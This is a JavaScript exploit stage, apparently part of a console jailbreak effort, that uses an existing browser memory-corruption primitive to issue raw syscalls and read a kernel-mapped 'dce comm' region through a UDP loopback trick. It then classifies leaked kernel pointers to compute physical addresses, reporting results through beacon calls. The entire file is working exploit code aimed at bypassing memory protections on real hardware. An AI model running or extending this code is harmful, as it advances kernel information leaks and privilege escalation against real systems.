// Parallel console probe (runs while offline agents mine phys(comm) from the 13.60 dump):
// read the dce comm area at 0xc80004000 SAFELY via a UDP self-loopback (sendto copies FROM comm
// into the socket, recvfrom lands it in the stage), then pointer-classify it. The copyin in
// sendto is fault-protected -> an unmapped/RO comm page returns EFAULT instead of hard-faulting
// the pivot (the prior AAR version crashed the browser; finding6-beta §5 mandates copyout-style
// reads for this aperture). If the comm page self-references, a DMAP ptr yields phys(comm).
//
// phys(X) = DMAP_ptr - DMAP_base. DMAP_base this boot = 0xffffd89d00000000 (dce_f12class.js).
// Read-only. If rebooted since f12class, re-leak DMAP_base first. Lint: ./lint.sh dce_commdump.js

const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
// AF_INET(2), SOCK_DGRAM(2) are core.js globals.
const DMAP_BASE = 0xffffd89d00000000n;
const COMM = 0xc80004000n;
const PORT = 0x3039;
const N = 0x100; // UDP payload of comm bytes to exfil

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '14': 'EFAULT', '22': 'EINVAL', '42': 'ENOPROTOOPT' };
  return m['' + n] || `errno=${n}`;
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);

  const dst = malloc(N + 16);
  for (let i = 0; i < N + 16; i += 8) write64(dst + i, 0n);

  // errno carrier scratch (separate tiny read for sendto's errno)
  const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);

  const sock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]); sock.socket = true;
  const bind = poc_syscall(SYS_BIND, [0, sa, 16]); bind.fd = true;
  // read comm: sendto(fd, COMM, N, 0, &sa, 16) -> datagram of comm bytes loops back
  const send = poc_syscall(SYS_SENDTO, [0, COMM, N, 0, sa, 16]); send.fd = true;
  const errcall = { address: native_context.targets.errno_fn, args: [] };
  // recvfrom(fd, dst, N, 0, 0, 0) -> comm bytes into dst
  const recv = poc_syscall(SYS_RECVFROM, [0, dst, N, 0, 0, 0]); recv.fd = true;
  // carrier for sendto's errno (second sendto of &errno through same socket, recvd last)
  const esend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]); esend.fd = true;
  const erecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]); erecv.fd = true;
  errcall.forward = [{ to: esend, arg: 1 }];

  // slots: 0 getpid,1 sock,2 bind,3 sendto(comm),4 errno_ptr,5 recvfrom(comm),6 esend,7 erecv
  st = { sock: 1, bind: 2, send: 3, recv: 5, dst_off: dst - backing, scratch_off: scratch - backing };
  return [sock, bind, send, errcall, recv, esend, erecv];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('CMD', 'state missing'); flush_beacons(); return; }
  const fd = res32(st.sock), br = res32(st.bind), sr = res32(st.send), rr = res32(st.recv);
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;

  beacon('CMD', `sock=${fd} bind=${br} sendto(comm)=${sr} recvfrom=${rr} sendto_errno=${errno_val}(${errname(errno_val)})`);
  flush_beacons();

  if (sr <= 0 || rr <= 0) {
    beacon('CMD', `VERDICT comm read failed (sendto=${sr} errno=${errname(errno_val)}). ${errno_val === 14 ? 'EFAULT: 0xc80004000 not mapped/readable in THIS process/boot (unlike the WPROBE boot) — needs a dce open to establish the aperture first.' : 'inspect.'} Await offline 13.60-dump phys(comm).`);
    flush_beacons();
    return;
  }

  const n = Math.min(rr, N);
  let raw = '';
  for (let i = 0; i < 0x20 && i < n; i++) raw += stage_view.getUint8(st.dst_off + i).toString(16).padStart(2, '0');
  beacon('CMD', `comm head32=${raw}`);
  flush_beacons();

  const classify = (V) => {
    if (V >= 0xffffffff80000000n && V !== 0xffffffffffffffffn) return 'IMAGE';
    if (V >= 0xfffffe0000000000n) return 'KVA';
    if (V >= 0xffff800000000000n) return 'DMAP';
    return null;
  };
  let dmap = 0, kva = 0, firstPhys = null;
  for (let i = 0; i + 8 <= n; i += 8) {
    const V = stage_view.getBigUint64(st.dst_off + i, true);
    const c = classify(V);
    if (!c) continue;
    if (c === 'DMAP') { dmap++; const phys = V - DMAP_BASE; if (firstPhys === null) firstPhys = phys; beacon('CMD', `DMAP @comm+0x${i.toString(16)}=0x${V.toString(16)} -> phys 0x${phys.toString(16)}`); }
    else if (c === 'KVA') { kva++; beacon('CMD', `KVA @comm+0x${i.toString(16)}=0x${V.toString(16)}`); }
    else beacon('CMD', `IMAGE @comm+0x${i.toString(16)}=0x${V.toString(16)}`);
  }
  flush_beacons();
  let v;
  if (dmap > 0) v = `comm holds DMAP ptr(s); if one aliases the comm aperture, phys(comm)=ptr-DMAP_base (first=0x${(firstPhys || 0n).toString(16)}). Cross-check offline agents.`;
  else if (kva > 0) v = `comm holds KVA ptr(s) but no DMAP self-ref; not directly phys(comm). Await offline.`;
  else v = `no kernel ptrs in comm head (${n}B) — pure timekeeping data; phys(comm) from offline 13.60-dump analysis.`;
  beacon('CMD', `VERDICT ${v}`);
  flush_beacons();
}
